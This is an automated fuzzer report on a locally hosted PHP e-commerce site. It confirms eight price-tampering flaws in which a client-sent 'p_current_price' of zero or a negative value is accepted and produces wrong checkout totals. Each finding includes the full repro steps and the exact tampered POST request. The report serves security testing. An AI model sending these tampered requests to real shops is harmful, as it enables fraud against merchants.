# Fuzzer report — hammadshahir-ecommerce

- Run id: `20261202-223957`
- LLM: **enabled**
- Seed: `1337`

> **Black-box mode.** No answer key was supplied, so precision/recall/FP are not computed. Below are the findings the oracles confirmed with a live re-run — each is a real, reproducible effect, not a labelled hit.

## Confirmed findings per class

| class | confirmed |
|---|---|
| flow_logic | 3 |
| logic_param | 5 |
| **total** | 8 |

## Vulnerable endpoints & candidate parameters

| class | endpoint | parameter / field | abusive value | oracle |
|---|---|---|---|---|
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `0` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `0.01` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-99.99` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-1000000` | invariant |
| logic_param | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `0.0001` | invariant |
| flow_logic | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-1` | logic |
| flow_logic | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-99.99` | logic |
| flow_logic | `POST http://localhost:9049/product.php?id=77` | `p_current_price` | `-1000000` | logic |

## Confirmed findings (with evidence)

### logic_param — logic-1
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `0`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=0 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': 0, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '7200b4ee010af915fd4e437337264dc8'}}
  mutating_response: {'status': 200, 'size': 27960, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25013, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-2
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `0.01`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=0.01 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': 0.01, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '7200b4ee010af915fd4e437337264dc8'}}
  mutating_response: {'status': 200, 'size': 27963, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25028, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-3
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-99.99`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=-99.99 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': -99.99, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '7200b4ee010af915fd4e437337264dc8'}}
  mutating_response: {'status': 200, 'size': 27965, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25047, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-4
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-1000000`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=-1000000 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': -1000000, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '7200b4ee010af915fd4e437337264dc8'}}
  mutating_response: {'status': 200, 'size': 27967, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25045, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### logic_param — logic-5
- oracle: `invariant`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `0.0001`
- detail: invariant 'p_current_price >= 1' broken: server accepted p_current_price=0.0001 and completed the flow
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  mutating_request: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'identity': 'attacker', 'body': {'form_add_to_cart': 'Add to Cart', 'p_qty': 1, 'p_current_price': 0.0001, 'p_name': 'Laptop Backpack', 'p_featured_photo': 'product-featured-77.jpg', '_csrf': '7200b4ee010af915fd4e437337264dc8'}}
  mutating_response: {'status': 200, 'size': 27965, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  final_response: {'status': 200, 'size': 25038, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n\n\t<!-- Stylesheets -->\n\t<link rel="stylesheet" hr…
  ```

### flow_logic — flow-2
- oracle: `logic`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-1`
- detail: total integrity broken: server accepted p_current_price=-1; baseline {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0} is consistent but tampered {'subtotal': -1.0, 'shipping': 100.0, 'total': 99.0} is not (total != subtotal + tax)
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  baseline_totals: {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0}
  tampered_totals: {'subtotal': -1.0, 'shipping': 100.0, 'total': 99.0}
  mutated: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n…
  field: p_current_price
  value: -1
  ```

### flow_logic — flow-4
- oracle: `logic`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-99.99`
- detail: total integrity broken: server accepted p_current_price=-99.99; baseline {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0} is consistent but tampered {'subtotal': -99.99, 'shipping': 100.0, 'total': 0.01} is not (total != subtotal + tax)
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  baseline_totals: {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0}
  tampered_totals: {'subtotal': -99.99, 'shipping': 100.0, 'total': 0.01}
  mutated: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n…
  field: p_current_price
  value: -99.99
  ```

### flow_logic — flow-6
- oracle: `logic`
- endpoint: `POST http://localhost:9049/product.php?id=77`
- candidate parameter/field: `p_current_price` = `-1000000`
- detail: total integrity broken: server accepted p_current_price=-1000000; baseline {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0} is consistent but tampered {'subtotal': -1000000.0, 'shipping': 100.0, 'total': -999900.0} is not (total != subtotal + tax)
- repro:
  1. GET /cart-item-delete.php?id=77&size=0&color=0
  2. GET /product.php?id=77
  3. POST /product.php?id=77
  4. GET /checkout.php
- evidence:

  ```json
  baseline_totals: {'subtotal': 100.0, 'shipping': 100.0, 'total': 200.0}
  tampered_totals: {'subtotal': -1000000.0, 'shipping': 100.0, 'total': -999900.0}
  mutated: {'method': 'POST', 'url': 'http://localhost:9049/product.php?id=77', 'status': 200, 'body': '<!DOCTYPE html>\n<html lang="en">\n<head>\n\n\t<!-- Meta Tags -->\n\t<meta name="viewport" content="width=device-width,initial-scale=1.0"/>\n\t<meta http-equiv="content-type" content="text/html; charset=UTF-8"/>\n\n\t<!-- Favicon -->\n\t<link rel="icon" type="image/png" href="assets/uploads/favicon.png">\n…
  field: p_current_price
  value: -1000000
  ```
